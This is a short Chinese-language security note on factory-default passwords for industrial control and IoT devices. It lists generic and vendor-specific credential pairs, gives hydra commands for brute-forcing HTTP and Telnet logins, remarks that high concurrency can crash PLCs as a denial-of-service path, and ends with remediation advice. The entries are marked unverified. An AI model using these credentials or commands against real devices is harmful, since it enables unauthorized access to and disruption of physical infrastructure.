---
title: [ICS/IoT] 工控与物联设备默认口令清单
cve: -
severity: high
cvss: 8.6
product: PLC / HMI / 摄像头 / 网关 / 路由器
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
大量工控与物联设备出厂口令从未改过，一份清单能覆盖很大比例。

## 常见组合
```
admin / admin
admin / 12345
admin / password
admin / (空)
root / root
root / (空)
service / service
user / user
888888 / 888888
666666 / 666666
```

## 厂商特定
```
海康    admin / 12345（老固件）
大华    admin / admin 或 888888
西门子  （无默认，需要设）
施耐德  USER / USER
罗克韦尔 （无默认）
研华    admin / admin
华为    admin / Admin@huawei
TP-Link admin / admin
```

## 检测（限速，别打挂设备）
```bash
# hydra 对 HTTP Basic
hydra -C creds.txt -t 4 -W 3 <target> http-get /login

# 对 Telnet
hydra -C creds.txt -t 2 <target> telnet
```

工控设备并发极敏感，`-t` 超过 4 容易打挂 PLC（这也是 DoS 的现成路径）。

## 修复
```
改默认口令
网络隔离
关掉不需要的管理协议（Telnet / HTTP）
```
